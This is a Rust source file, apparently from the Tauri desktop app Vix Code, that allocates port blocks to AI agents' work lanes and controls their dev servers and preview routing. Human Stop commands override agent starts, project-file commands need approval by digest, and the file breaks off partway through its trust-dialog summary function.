//! One registry per live sidecar. Only a running lane may route browser traffic, and its
//! destination is always the port we assigned, never one supplied by the webview or a project.
use std::collections::{HashMap, HashSet};
use std::future::Future;
use std::net::{Ipv4Addr, Ipv6Addr, TcpListener};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use serde_json::{json, Map, Value};
use tauri::{AppHandle, State};
use tokio::sync::Mutex as AsyncMutex;
use uuid::Uuid;

use crate::commands::AppState;
use crate::engine::Session;
use crate::failure::Failure;
use crate::personal_env::PersonalEnv;
use crate::preview::Preview;
use crate::projects::{Project, Projects};

const BLOCK: u16 = 10;
/// The agents' work put together in a copy of its own, packages included.
const TOGETHER: Option<Duration> = Some(Duration::from_secs(180));
const QUICK: Option<Duration> = Some(Duration::from_secs(20));
/// How long a finished app waits for the agents' own servers to stop. One that takes longer still stops.
const MAKE_WAY: Duration = Duration::from_millis(if cfg!(test) { 200 } else { 5_000 });
/// The most files an app's answer names.
const MOST_KEPT: usize = 200;

fn free(port: u16) -> bool {
    TcpListener::bind((Ipv4Addr::LOCALHOST, port)).is_ok()
        && TcpListener::bind((Ipv6Addr::LOCALHOST, port)).map_or_else(|e| e.kind() == std::io::ErrorKind::AddrNotAvailable, |_| true)
}

/// `free`, asked again over a short wait before it says no. Allocators find a block by binding each port for an
/// instant (`first_block` here, in a parallel test, in a second Vix Code build), so a single failed bind can be another
/// allocator's probe; only a port still taken after the wait belongs to someone else.
async fn free_settled(port: u16) -> bool {
    for wait in [0, 25, 100] {
        tokio::time::sleep(Duration::from_millis(wait)).await;
        if free(port) {
            return true;
        }
    }
    false
}

fn first_block(used: &HashSet<u16>, available: impl Fn(u16) -> bool) -> Result<u16, Failure> {
    (41000..=u16::MAX - (BLOCK - 1))
        .step_by(BLOCK as usize)
        .find(|&base| !used.contains(&base) && (base..base + BLOCK).all(&available))
        .ok_or_else(|| Failure::new("noPorts", "No block of ten ports is available."))
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum Server {
    Stopped,
    Starting,
    Running,
}

struct Lane {
    project: Uuid,
    port: u16,
    server: Server,
    /// The last lines of a server that didn't start, as the engine redacted them; empty once it's started again.
    output: Vec<String>,
    /// The person stopped it: their agent doesn't start it until they have. Kept while the app runs.
    stopped_by_person: bool,
    /// Its agent started it, so it goes when that agent is stopped.
    by_agent: bool,
    /// A finished app (`run_app`): the engine makes one for as long as it takes, and stops it whenever it's told to.
    app: bool,
    /// The engine may still have the app that ran here: it's stopped before the next one.
    left: bool,
    /// How often it was stopped, or its agent was: a finished app being made (`Making`) and a start an agent asked for know by
    /// it that a Stop came for them.
    stops: u64,
    // Serialize lifecycle commands for this lane only. Notifications never take this lock.
    gate: Arc<AsyncMutex<()>>,
}

/// A finished app from the moment it's asked for (`run_app`).
struct Making {
    gate: Arc<AsyncMutex<()>>,
    stops: u64,
}

impl Making {
    /// It was stopped or put away since. A run asked for after that doesn't undo it.
    fn ended(&self, lane: Option<&Lane>) -> bool {
        lane.is_none_or(|lane| !Arc::ptr_eq(&lane.gate, &self.gate) || lane.stops != self.stops)
    }
}

/// Port blocks reserved for a coordinator's lanes before the engine starts them (`coordinatorEnvironmentsV1`): its
/// project and the blocks none of its lanes holds yet.
struct Pool {
    project: Uuid,
    ports: Vec<u16>,
}

/// The lowest aligned block the engine accepts as a `portBase`.
const FIRST_PORT: u16 = 41000;
const LAST_BASE: u16 = 65526;
/// Lines of a failed server kept for the lane's agent.
const OUTPUT_LINES: usize = 20;

#[derive(Default)]
pub(crate) struct Environments {
    lanes: Mutex<HashMap<Uuid, Lane>>,
    /// By coordinator. Locked after `lanes` whenever both are held.
    pools: Mutex<HashMap<Uuid, Pool>>,
    preview: Option<Arc<Preview>>,
}

fn missing() -> Failure {
    Failure::new("threadNotFound", "That environment isn't available.")
}

fn stopped_by_person() -> Failure {
    Failure::new("browserServerStopped", crate::browser_policy::SERVER_STOPPED)
}

fn app_stopped() -> Failure {
    Failure::new("appStopped", "The app was stopped.")
}

fn changed() -> Failure {
    Failure::new("projectFileChanged", "Review the current project file before running it.")
}

impl Environments {
    pub(crate) fn new(preview: Option<Arc<Preview>>) -> Self {
        Self {
            preview,
            ..Default::default()
        }
    }

    /// Every block a lane or a coordinator's reservation holds.
    fn used(lanes: &HashMap<Uuid, Lane>, pools: &HashMap<Uuid, Pool>) -> HashSet<u16> {
        lanes
            .values()
            .map(|lane| lane.port)
            .chain(pools.values().flat_map(|pool| pool.ports.iter().copied()))
            .collect()
    }

    fn reserve(&self, thread: Uuid, project: Uuid, gate: Arc<AsyncMutex<()>>) -> Result<u16, Failure> {
        let mut lanes = self.lanes.lock().unwrap();
        if lanes.contains_key(&thread) {
            return Err(Failure::new("threadExists", "That thread already has an environment."));
        }
        let port = first_block(&Self::used(&lanes, &self.pools.lock().unwrap()), free)?;
        lanes.insert(
            thread,
            Lane {
                project,
                port,
                server: Server::Stopped,
                output: vec![],
                stopped_by_person: false,
                by_agent: false,
                app: false,
                left: false,
                stops: 0,
                gate,
            },
        );
        Ok(port)
    }

    pub(crate) fn release(&self, thread: Uuid) {
        let mut lanes = self.lanes.lock().unwrap();
        if lanes.remove(&thread).is_some() {
            if let Some(preview) = &self.preview {
                preview.remove(thread);
            }
        }
    }

    pub(crate) fn disconnect(&self) {
        for (id, _) in self.lanes.lock().unwrap().drain() {
            if let Some(preview) = &self.preview {
                preview.remove(id);
            }
        }
        self.pools.lock().unwrap().clear();
    }

    /// A block for each lane a coordinator may start, held for it until one of its lanes takes it or it ends. Fewer
    /// than asked when the ports run out; none is an error only when there is none at all.
    pub(crate) fn reserve_pool(&self, coordinator: Uuid, project: Uuid, count: usize) -> Result<Vec<u16>, Failure> {
        let lanes = self.lanes.lock().unwrap();
        let mut pools = self.pools.lock().unwrap();
        if pools.contains_key(&coordinator) {
            return Err(Failure::new("coordinatorExists", "That coordinator is already running."));
        }
        let mut used = Self::used(&lanes, &pools);
        let mut ports = Vec::new();
        while ports.len() < count {
            match first_block(&used, free) {
                Ok(port) => {
                    used.insert(port);
                    ports.push(port);
                }
                Err(error) if ports.is_empty() => return Err(error),
                Err(_) => break,
            }
        }
        pools.insert(
            coordinator,
            Pool {
                project,
                ports: ports.clone(),
            },
        );
        Ok(ports)
    }

    /// The coordinator ended (or never started): the blocks none of its lanes took are free again.
    pub(crate) fn release_pool(&self, coordinator: Uuid) {
        self.pools.lock().unwrap().remove(&coordinator);
    }

    /// One `coordinator.activity`, as the engine sent it and before the window hears it: a lane that took a block of
    /// its coordinator's reservation (`lane`'s `portBase`) has an environment from now on, so its `environment.state`
    /// is routed as a lane Vix Code started; a lane whose start failed gives it back; the end frees the rest. A block
    /// that isn't the coordinator's, or a lane of another project, changes nothing.
    pub(crate) fn coordinator_activity(&self, params: &Value) {
        let id = |key: &str| params[key].as_str().and_then(|s| Uuid::parse_str(s).ok());
        let Some(coordinator) = id("coordinator") else { return };
        match params["kind"].as_str() {
            Some("lane") => {
                let (Some(lane), Some(port)) = (id("lane"), params["portBase"].as_u64().and_then(|p| u16::try_from(p).ok())) else {
                    return;
                };
                let project = params
                    .pointer("/project/id")
                    .and_then(Value::as_str)
                    .and_then(|s| Uuid::parse_str(s).ok());
                let mut lanes = self.lanes.lock().unwrap();
                let mut pools = self.pools.lock().unwrap();
                let Some(pool) = pools.get_mut(&coordinator).filter(|pool| Some(pool.project) == project) else {
                    return;
                };
                let Some(index) = pool.ports.iter().position(|&p| p == port) else {
                    return;
                };
                if lanes.contains_key(&lane) {
                    return;
                }
                pool.ports.remove(index);
                lanes.insert(
                    lane,
                    Lane {
                        project: pool.project,
                        port,
                        server: Server::Stopped,
                        output: vec![],
                        stopped_by_person: false,
                        by_agent: false,
                        app: false,
                        left: false,
                        stops: 0,
                        gate: Default::default(),
                    },
                );
            }
            Some("laneFailed") => {
                let Some(lane) = id("lane") else { return };
                let mut lanes = self.lanes.lock().unwrap();
                let mut pools = self.pools.lock().unwrap();
                let Some(pool) = pools.get_mut(&coordinator) else { return };
                if lanes
                    .get(&lane)
                    .is_some_and(|l| l.project == pool.project && l.server == Server::Stopped)
                {
                    let taken = lanes.remove(&lane).unwrap();
                    pool.ports.push(taken.port);
                }
            }
            Some("end") => self.release_pool(coordinator),
            _ => {}
        }
    }

    /// A lane the engine put back after a restart, with the block it recorded (`thread.list`'s `portBase`): routed
    /// again, its dev server stopped (only the person's Start runs it, after the trust check). A block outside the
    /// engine's range, unaligned, or held by another lane is refused. True when the lane has that block now.
    pub(crate) fn adopt(&self, thread: Uuid, project: Uuid, port: u64) -> bool {
        let Some(port) = u16::try_from(port)
            .ok()
            .filter(|p| (FIRST_PORT..=LAST_BASE).contains(p) && p % BLOCK == 0)
        else {
            return false;
        };
        let mut lanes = self.lanes.lock().unwrap();
        if let Some(lane) = lanes.get(&thread) {
            return lane.port == port && lane.project == project;
        }
        if Self::used(&lanes, &self.pools.lock().unwrap()).contains(&port) {
            return false;
        }
        lanes.insert(
            thread,
            Lane {
                project,
                port,
                server: Server::Stopped,
                output: vec![],
                stopped_by_person: false,
                by_agent: false,
                app: false,
                left: false,
                stops: 0,
                gate: Default::default(),
            },
        );
        true
    }

    /// The person stopped the lane's server and hasn't started it since.
    pub(crate) fn stopped_by_person(&self, thread: Uuid) -> bool {
        self.lanes.lock().unwrap().get(&thread).is_some_and(|lane| lane.stopped_by_person)
    }

    fn set_stopped_by_person(&self, thread: Uuid) {
        if let Some(lane) = self.lanes.lock().unwrap().get_mut(&thread) {
            lane.stopped_by_person = true;
            lane.stops += 1;
        }
    }

    /// The person starts or looks at this agent's server while it runs: whoever started it, it's theirs now. False when
    /// there's none running.
    pub(crate) fn taken_over(&self, thread: Uuid) -> bool {
        let mut lanes = self.lanes.lock().unwrap();
        let Some(lane) = lanes.get_mut(&thread).filter(|lane| lane.server != Server::Stopped) else {
            return false;
        };
        lane.by_agent = false;
        true
    }

    fn stops(&self, thread: Uuid) -> u64 {
        self.lanes.lock().unwrap().get(&thread).map_or(0, |lane| lane.stops)
    }

    /// A finished app is asked for: it has its lane from now on, so a Stop finds it before the engine has heard of it.
    fn begin_app(&self, app: Uuid, project: Uuid) -> Result<Making, Failure> {
        if self.port(app).is_none() {
            self.reserve(app, project, Default::default())?;
        }
        let mut lanes = self.lanes.lock().unwrap();
        let lane = lanes.get_mut(&app).ok_or_else(missing)?;
        lane.app = true;
        lane.stopped_by_person = false;
        Ok(Making {
            gate: lane.gate.clone(),
            stops: lane.stops,
        })
    }

    fn ended(&self, app: Uuid, making: &Making) -> bool {
        making.ended(self.lanes.lock().unwrap().get(&app))
    }

    fn set_left(&self, app: Uuid, left: bool) {
        if let Some(lane) = self.lanes.lock().unwrap().get_mut(&app) {
            lane.left = left;
        }
    }

    fn disable(&self, thread: Uuid) {
        let mut lanes = self.lanes.lock().unwrap();
        if let Some(lane) = lanes.get_mut(&thread) {
            lane.server = Server::Stopped;
            if let Some(preview) = &self.preview {
                preview.remove(thread);
            }
        }
    }

    /// The last lines the lane's server wrote when it didn't start or stopped by itself.
    fn output(&self, thread: Uuid) -> Vec<String> {
        self.lanes
            .lock()
            .unwrap()
            .get(&thread)
            .map(|lane| lane.output.clone())
            .unwrap_or_default()
    }

    pub(crate) fn notification(&self, mut params: Value) -> Option<Value> {
        let thread: Uuid = params["thread"].as_str()?.parse().ok()?;
        let mut lanes = self.lanes.lock().unwrap();
        let lane = lanes.get_mut(&thread)?;
        // A late notification after Stop must never reopen a route. Only our Start command
        // can move a lane out of Stopped, even if the engine answers out of order.
        lane.server = match params["state"].as_str()? {
            "running" if lane.server != Server::Stopped => Server::Running,
            "starting" if lane.server == Server::Starting => Server::Starting,
            "failed" | "stopped" => Server::Stopped,
            _ => return None,
        };
        lane.output = match (params["state"].as_str(), params["lines"].as_array()) {
            (Some("failed"), Some(lines)) => lines
                .iter()
                .rev()
                .take(OUTPUT_LINES)
                .rev()
                .filter_map(Value::as_str)
                .map(str::to_owned)
                .collect(),
            _ => vec![],
        };
        params["port"] = json!(lane.port);
        params["preview"] = json!(self.preview.as_ref().map(|p| p.url(thread)));
        if let Some(preview) = &self.preview {
            if lane.server == Server::Running {
                preview.register(thread, lane.port);
            } else {
                preview.remove(thread);
            }
        }
        Some(params)
    }

    /// The lane's port block, for its terminal's `PORT` and `VIX_PORT_BASE`.
    pub(crate) fn project(&self, thread: Uuid) -> Option<Uuid> {
        self.lanes.lock().unwrap().get(&thread).map(|lane| lane.project)
    }

    pub(crate) fn port(&self, thread: Uuid) -> Option<u16> {
        self.lanes.lock().unwrap().get(&thread).map(|lane| lane.port)
    }

    /// The lane's own dev port while its server runs: what its preview window loads (preview_window.rs).
    pub(crate) fn running_port(&self, thread: Uuid) -> Result<u16, Failure> {
        let lanes = self.lanes.lock().unwrap();
        let lane = lanes.get(&thread).ok_or_else(missing)?;
        if lane.server != Server::Running {
            return Err(Failure::new("devStopped", "Start the dev server first."));
        }
        Ok(lane.port)
    }

    /// The lane's dev port and its server's state as a word (`running`, `starting`, `stopped`), for the agent's browser
    /// answers (`browser.rs`); None for a lane without an environment.
    pub(crate) fn server(&self, thread: Uuid) -> Option<(u16, &'static str)> {
        let lanes = self.lanes.lock().unwrap();
        let lane = lanes.get(&thread)?;
        let word = match lane.server {
            Server::Running => "running",
            Server::Starting => "starting",
            Server::Stopped => "stopped",
        };
        Some((lane.port, word))
    }

    fn address(&self, thread: Uuid) -> Result<String, Failure> {
        let lanes = self.lanes.lock().unwrap();
        if lanes.get(&thread).ok_or_else(missing)?.server != Server::Running {
            return Err(Failure::new("devStopped", "Start the dev server first."));
        }
        self.preview
            .as_ref()
            .map(|p| p.url(thread))
            .ok_or_else(|| Failure::new("previewUnavailable", "The preview isn't available."))
    }
}

async fn registered(registry: &Projects, id: Uuid) -> Result<Project, Failure> {
    registry
        .get(id)
        .await
        .ok_or_else(|| Failure::new("projectMissing", "That project isn't in Vix Code any more."))
}

impl Session {
    pub(crate) async fn inspect(&self, registry: &Projects, project: &Project) -> Result<Value, Failure> {
        if !self.environments_v1 {
            return Ok(json!({"trusted":false}));
        }
        let mut result = self.request("environment.inspect", json!({"project":project}), QUICK).await?;
        if !result.is_object() {
            return Err(Failure::new("invalidProjectFile", "Couldn't inspect the project file."));
        }
        let approved = registry.approved_file(project.id);
        result["trusted"] = json!(approved.is_some() && result["file"]["sha256"].as_str() == approved.as_deref());
        Ok(result)
    }

    pub(crate) async fn start_lane(
        &self,
        registry: &Projects,
        thread: Uuid,
        project: Uuid,
        mut params: Value,
        digest: Option<String>,
    ) -> Result<Value, Failure> {
        if let Some(digest) = digest {
            if !self.environments_v1 || registry.approved_file(project).as_deref() != Some(&digest) {
                return Err(changed());
            }
            params["trustedSha256"] = json!(digest);
        }
        if !self.environments_v1 {
            return self.start_thread(thread, project, params).await;
        }
        let gate = Arc::new(AsyncMutex::new(()));
        let _creating = gate.lock().await;
        params["portBase"] = json!(self.environments.reserve(thread, project, gate.clone())?);
        let result = match registered(registry, project).await {
            Ok(_) => self.start_thread(thread, project, params).await,
            Err(error) => Err(error),
        };
        // A timeout is ambiguous. Don't reassign the block if the copy could still be starting.
        if result.as_ref().is_err_and(|e| e.reason != "engineTimeout") {
            self.environments.release(thread);
        }
        result
    }

    /// Starts the lane's dev server. When the engine says that would run what the project doesn't have (a lane whose agent
    /// works without asking), the person is asked natively with all of it, and a yes counts for exactly that: a copy that
    /// changed meanwhile asks again. In Never ask the engine asks nothing.
    async fn start_server(
        &self,
        registry: &Projects,
        confirmations: &crate::confirm::Confirmations,
        thread: Uuid,
        given: Given,
    ) -> Result<(), Failure> {
        let project = self.environments.project(thread).filter(|_| self.found_server_v1);
        let given = match project {
            Some(project) if names_no_server(&self.inspect(registry, &registered(registry, project).await?).await?) => Given::found(),
            _ => given,
        };
        let mut action = Action::Start(given.clone());
        loop {
            let refused = match self.control(registry, thread, action).await {
                Err(error) if error.reason == "startNeedsYou" => error,
                answer => return answer,
            };
            let Some(accept) = refused.accept.clone() else {
                return Err(refused);
            };
            confirmations.require(Some(crate::confirm::start_question(&refused))).await?;
            action = Action::AcceptedStart(given.clone(), *accept);
        }
    }

    async fn control(&self, registry: &Projects, thread: Uuid, action: Action) -> Result<(), Failure> {
        let env = &self.environments;
        let (gate, app) = {
            let lanes = env.lanes.lock().unwrap();
            let lane = lanes.get(&thread).ok_or_else(missing)?;
            (lane.gate.clone(), lane.app)
        };
        // Before the wait too: an agent's start already waiting for the gate must not run after the person's Stop.
        if matches!(action, Action::Stop) {
            env.set_stopped_by_person(thread);
        }
        // `run_app` holds the gate until the engine has put the app together, and only this ends that early.
        if app && matches!(action, Action::Stop | Action::Archive) {
            env.set_stopped_by_person(thread);
            env.disable(thread);
            self.stop_app(thread).await?;
            if matches!(action, Action::Stop) {
                return Ok(());
            }
        }
        let _changing = gate.lock().await;
        let (project, port, server) = {
            let lanes = env.lanes.lock().unwrap();
            let lane = lanes.get(&thread).filter(|l| Arc::ptr_eq(&l.gate, &gate)).ok_or_else(missing)?;
            (lane.project, lane.port, lane.server)
        };
        let agent = match action {
            Action::AgentStart(_, stops) => Some(stops),
            _ => None,
        };
        let accepted = match &action {
            Action::AcceptedStart(_, accepted) => Some(accepted.clone()),
            _ => None,
        };
        match action {
            Action::Start(given) | Action::AgentStart(given, _) | Action::AcceptedStart(given, _) => {
                if agent.is_some() && env.stopped_by_person(thread) {
                    return Err(stopped_by_person());
                }
                registered(registry, project).await?;
                // Without a digest the engine refuses a file that names a dev command: it still needs the person's approval.
                let digest = if given.found {
                    None
                } else {
                    Some(registry.approved_file(project).ok_or_else(changed)?)
                };
                if server != Server::Stopped {
                    if let (None, Some(lane)) = (agent, env.lanes.lock().unwrap().get_mut(&thread)) {
                        lane.by_agent = false;
                    }
                    return Ok(());
                }
                // The agent was stopped while this start waited.
                if agent.is_some_and(|stops| stops != env.stops(thread)) {
                    return Err(stopped_by_person());
                }
                if !free_settled(port).await {
                    return Err(Failure::new("portBusy", "The environment's dev port is in use."));
                }
                // The engine can report readiness before replying to this request.
                {
                    let mut lanes = env.lanes.lock().unwrap();
                    let lane = lanes.get_mut(&thread).ok_or_else(missing)?;
                    lane.server = Server::Starting;
                    lane.output.clear();
                    lane.stopped_by_person = false;
                    lane.by_agent = agent.is_some();
                }
                let mut params = json!({"thread":thread,"trustedSha256":digest});
                // Only an engine that takes them gets them (an older one never sees the field).
                if let Some(team) = given.team.filter(|_| self.team_environment_v1) {
                    params["teamEnvironment"] = Value::Object(team);
                }
                if !given.looked_up.is_empty() {
                    params["lookedUp"] = Value::Object(given.looked_up);
                }
                if let Some(accepted) = accepted {
                    params["accepted"] = accepted.into();
                }
                if let Err(error) = self.request("environment.start", params, QUICK).await {
                    env.disable(thread);
                    if error.reason == "engineTimeout" {
                        // The engine may already be launching a process we can no longer preview.
                        let _ = self.request("environment.stop", json!({"thread":thread}), QUICK).await;
                    }
                    return Err(error);
                }
            }
            Action::Stop | Action::Archive => {
                // Revoke routing before the dev process frees its listening socket. Keep the
                // port block reserved until the engine acknowledges the stop.
                if matches!(action, Action::Stop) {
                    env.set_stopped_by_person(thread);
                }
                env.disable(thread);
                // An app's was sent before the wait.
                if !app {
                    self.request("environment.stop", json!({"thread":thread}), QUICK).await?;
                }
                if matches!(action, Action::Archive) {
                    env.release(thread);
                }
            }
        }
        Ok(())
    }

    /// A lane's agent starts its dev server and waits until it answers, fails or `patience` passes: the same Start as the
    /// person's button: the dev command of the project's file as the person approved it, by its digest, or the copy's own
    /// when the file names none. A file
    /// they haven't approved, or that changed since, is refused in words that say what they have to do, and so is a
    /// server the person stopped, until they start it. Answers the
    /// lane's port, the server's state and, when it didn't start, its last lines.
    pub(crate) async fn start_for_agent(
        &self,
        registry: &Projects,
        thread: Uuid,
        given: Given,
        patience: Duration,
    ) -> Result<(u16, &'static str, Vec<String>), Failure> {
        let env = &self.environments;
        let no_server = || {
            Failure::new(
                "browserNoServer",
                "You have no dev server Vix Code can start here: the project's file (.vixentio/project.json) names no dev command. \
                 Open an address instead.",
            )
        };
        let project = env.project(thread).ok_or_else(no_server)?;
        let stops = env.stops(thread);
        if env.stopped_by_person(thread) {
            return Err(stopped_by_person());
        }
        if env.server(thread).is_some_and(|(_, word)| word == "stopped") {
            let project = registered(registry, project).await?;
            let read = self.inspect(registry, &project).await?;
            let found = self.found_server_v1 && names_no_server(&read);
            if !found && names_no_server(&read) {
                return Err(no_server());
            }
            if !found && read["trusted"] != true {
                return Err(Failure::new(
                    "browserServerNotApproved",
                    "The person hasn't approved this project's file (.vixentio/project.json), or it changed since they did, so its dev \
                     command doesn't run. Ask them to press Start server on the lane's Dev server row and review it, then try again.",
                ));
            }
            let given = if found { Given::found() } else { given };
            self.control(registry, thread, Action::AgentStart(given, stops)).await?;
        }
        self.wait_for_agent(thread, patience).await
    }

    /// Waits until the lane's server answers or stopped, for at most `patience`. Starts nothing.
    pub(crate) async fn wait_for_agent(&self, thread: Uuid, patience: Duration) -> Result<(u16, &'static str, Vec<String>), Failure> {
        let env = &self.environments;
        let until = tokio::time::Instant::now() + patience;
        loop {
            let (port, word) = env.server(thread).ok_or_else(missing)?;
            // The person stopped it while the agent waited: not a failure of the server's to fix.
            if env.stopped_by_person(thread) {
                return Err(stopped_by_person());
            }
            if word != "starting" || tokio::time::Instant::now() >= until {
                return Ok((port, word, env.output(thread)));
            }
            tokio::time::sleep(Duration::from_millis(200)).await;
        }
    }

    /// A request several agents worked on, run as one app: the engine puts their work together in a copy and starts one
    /// server on it. `app` stands where a lane's id does from then on (its state, its page, its stop). Asked again, the
    /// one that runs stops first: the agents may have gone on. `given` is looked up only for a project file whose command
    /// runs.
    pub(crate) async fn run_app(
        &self,
        registry: &Projects,
        app: Uuid,
        project: Uuid,
        request: Together<'_>,
        given: impl Future<Output = Result<Given, Failure>>,
    ) -> Result<AppRun, Failure> {
        let env = &self.environments;
        // A Stop from here on is about this run.
        let making = env.begin_app(app, project);
        // Whatever comes of the app: the agents are done, and what their servers hold is free again.
        self.make_way(request.all).await;
        let making = making?;
        let _changing = making.gate.lock().await;
        if env.ended(app, &making) {
            return Err(app_stopped());
        }
        let (port, left) = env
            .lanes
            .lock()
            .unwrap()
            .get(&app)
            .map(|lane| (lane.port, lane.left))
            .ok_or_else(missing)?;
        let read = self.inspect(registry, &registered(registry, project).await?).await?;
        let found = names_no_server(&read);
        if !found && read["trusted"] != true {
            return Err(Failure::new(
                "projectFileChanged",
                "Review this project's file first: start the dev server of one of the agents, then try again.",
            ));
        }
        let given = if found { Given::default() } else { given.await? };
        if left {
            env.disable(app);
            self.stop_app(app).await?;
        }
        if !free_settled(port).await {
            return Err(Failure::new("portBusy", "The app's port is in use."));
        }
        {
            let mut lanes = env.lanes.lock().unwrap();
            if making.ended(lanes.get(&app)) {
                return Err(app_stopped());
            }
            let lane = lanes.get_mut(&app).ok_or_else(missing)?;
            lane.server = Server::Starting;
            lane.output.clear();
            lane.left = true;
        }
        let digest = if found { None } else { registry.approved_file(project) };
        let mut params = json!({"app":app,"threads":request.threads,"portBase":port,"trustedSha256":digest});
        if request.check && self.features.finished_checks == crate::features::Availability::Available {
            params["check"] = json!(true);
        }
        if let Some(team) = given.team {
            params["teamEnvironment"] = Value::Object(team);
        }
        if !given.looked_up.is_empty() {
            params["lookedUp"] = Value::Object(given.looked_up);
        }
        let made = self.request("request.runApp", params, TOGETHER).await;
        // Stopped meanwhile. The engine may have heard of the Stop before it heard of the app.
        if env.ended(app, &making) {
            env.disable(app);
            if made.is_ok() {
                self.stop_app(app).await?;
            }
            return Err(app_stopped());
        }
        match made {
            Ok(answer) => {
                let run = AppRun::from(&answer);
                if !run.server {
                    env.disable(app);
                }
                Ok(run)
            }
            Err(error) => {
                env.disable(app);
                if error.reason == "engineTimeout" {
                    // It may still be at it. A stop that doesn't get through either is sent again before the next run.
                    let _ = self.stop_app(app).await;
                } else {
                    env.set_left(app, false);
                }
                Err(error)
            }
        }
    }

    /// Stops the finished app wherever it is: being put together, installed, started, checked or running. Its copy goes.
    async fn stop_app(&self, app: Uuid) -> Result<(), Failure> {
        match self.request("environment.stop", json!({"thread":app}), QUICK).await {
            // The engine has none by that id: nothing is left of it.
            Err(error) if error.reason != "threadNotFound" => Err(error),
            _ => {
                self.environments.set_left(app, false);
                Ok(())
            }
        }
    }

    /// The agents' own servers stop, all at once. One that is slow to is waited for a moment only, and stops by itself.
    async fn make_way(&self, threads: &[Uuid]) {
        let stops: Vec<_> = threads
            .iter()
            .map(|&thread| {
                let session = self.clone();
                tauri::async_runtime::spawn(async move { session.stand_down(thread, false).await })
            })
            .collect();
        let _ = tokio::time::timeout(MAKE_WAY, async {
            for stop in stops {
                let _ = stop.await;
            }
        })
        .await;
    }

    /// The person stopped the lane's agent: the server it started goes with it, and one it had just asked for doesn't start any
    /// more. One the person started stays.
    pub(crate) async fn agent_stopped(&self, thread: Uuid) {
        if let Some(lane) = self.environments.lanes.lock().unwrap().get_mut(&thread) {
            lane.stops += 1;
        }
        self.stand_down(thread, true).await;
    }

    /// An agent's own server makes way for the finished app's, or goes with its agent (`agents`: only one it started). Not
    /// the person's Stop: the agent may start it again when it goes on.
    async fn stand_down(&self, thread: Uuid, agents: bool) {
        let env = &self.environments;
        let Some(gate) = env.lanes.lock().unwrap().get(&thread).map(|lane| lane.gate.clone()) else {
            return;
        };
        let _changing = gate.lock().await;
        let started = env
            .lanes
            .lock()
            .unwrap()
            .get(&thread)
            .is_some_and(|lane| lane.server != Server::Stopped && (lane.by_agent || !agents));
        if started {
            env.disable(thread);
            let _ = self.request("environment.stop", json!({"thread":thread}), QUICK).await;
        }
    }

    pub(crate) async fn remove_environments(&self, registry: &Projects, project: Uuid) -> Result<(), Failure> {
        let ids: Vec<_> = self
            .environments
            .lanes
            .lock()
            .unwrap()
            .iter()
            .filter_map(|(&id, lane)| (lane.project == project).then_some(id))
            .collect();
        let mut result = Ok(());
        for thread in ids {
            if let Err(error) = self.control(registry, thread, Action::Archive).await {
                if error.reason != "threadNotFound" {
                    result = Err(error);
                }
            }
        }
        result
    }
}

/// Which lanes a finished app is made of (`threads`), whose servers make way for it (`all` of the request's), and whether
/// the engine checks it too.
pub(crate) struct Together<'a> {
    pub(crate) threads: &'a [Uuid],
    pub(crate) all: &'a [Uuid],
    pub(crate) check: bool,
}

/// What came of `request.runApp`.
#[derive(Debug, PartialEq, serde::Serialize)]
pub(crate) struct AppRun {
    /// A dev server is starting. Without one there is no page to open; the copy is there and can be checked.
    server: bool,
    /// Files where two agents added at one place and both were kept.
    kept: Vec<String>,
}

impl From<&Value> for AppRun {
    fn from(answer: &Value) -> Self {
        let kept = answer["kept"].as_array().into_iter().flatten().filter_map(Value::as_str);
        AppRun {
            // An older engine says nothing of it, and always starts one.
            server: answer["server"].as_bool().unwrap_or(true),
            kept: kept
                .filter_map(|path| crate::commands::change_path(path).ok())
                .take(MOST_KEPT)
                .collect(),
        }
    }
}

/// The project's file names no dev command, or there's no file.
fn names_no_server(inspected: &Value) -> bool {
    inspected["file"]["devCommand"].as_str().is_none_or(str::is_empty)
}

/// What a dev server is given at its start beside the project's own.
#[derive(Clone, Default)]
pub(crate) struct Given {
    /// The copy's own dev command runs, which nobody approved: it gets nothing else.
    found: bool,
    /// The team project's variables, when the lane's project is a team's.
    team: Option<Map<String, Value>>,
    /// The person's variables that were looked up for this start (references.rs).
    looked_up: Map<String, Value>,
}

impl Given {
    fn found() -> Self {
        Self {
            found: true,
            ..Self::default()
        }
    }
}

enum Action {
    Start(Given),
    /// The same once the person said yes to what the engine's `startNeedsYou` showed.
    AcceptedStart(Given, String),
    /// The same asked for by the lane's agent, when it had been stopped this often: refused after the person's Stop.
    AgentStart(Given, u64),
    /// The person's Stop.
    Stop,
    Archive,
}

#[tauri::command]
pub(crate) async fn environment_inspect(state: State<'_, AppState>, project_id: Uuid) -> Result<Value, Failure> {
    let project = registered(&state.projects, project_id).await?;
    let session = state.engine.session().await?;
    let mut result = session.inspect(&state.projects, &project).await?;
    crate::workspaces::add_runs(&mut result, &state.projects, &project, project_runs(&session));
    Ok(result)
}

/// The engine takes run actions in the project file (`projectRunsV1`).
fn project_runs(session: &Session) -> bool {
    session.features.project_runs == crate::features::Availability::Available
}

/// The most a project file may hold for its dialog to show all of it (the engine allows at most 32 included files).
const MAX_SHOWN_FILES: usize = 32;
const MAX_SHOWN_FILE: usize = 160;
const MAX_SHOWN_COMMAND: usize = 300;

fn unshowable() -> Failure {
    Failure::new(
        "projectFileUnshowable",
        "Vix Code can't show all of this project file in one dialog, so it can't be trusted. Keep each command on one short line.",
    )
}

/// What the trust dialog says: a fixed summary built only from the fields the engine checks, each shown whole. A file
/// with anything else, a long or multi-line command, hidden characters or too many files is refused rather than shown
/// in part, so the person never approves a command they didn't see.
fn trust_summary(root: &std::path::Path, file: &Value) -> Result<String, Failure> {
    let fields = file.as_object().ok_or_else(unshowable)?;
    const KNOWN: &[&str] = &["sha256", "include", "setup", "teardown", "devCommand", "devPort", "checks", "runs"];
    if fields.keys().any(|key| !KNOWN.contains(&key.as_str())) {
        return Err(unshowable());
    }
    let command = |key: &str| -> Result<Option<&str>, Failure> {
        match fields.get(key) {
            None | Some(Value::Null) => Ok(None),
            Some(Value::String(text)) if !text.trim().is_empty() && crate::confirm::shown_whole(text, MAX_SHOWN_COMMAND) => Ok(Some(text)),
            Some(_) => Err(unshowable()),
        }
    };
    let setup = command("setup")?;
    let teardown = command("teardown")?;
    let dev = command("devCommand")?;
    let port = match fields.get("devPort") {
        None | Some(Value::Null) => None,
        Some(port) => Some(port.as_u64().filter(|p| (1..=65535).contains(p)).ok_or_else(unshowable)?),
    };
    let files: Vec<&str> = match fields.get("include") {
        None | Some(Value::Null) => Vec::new(),
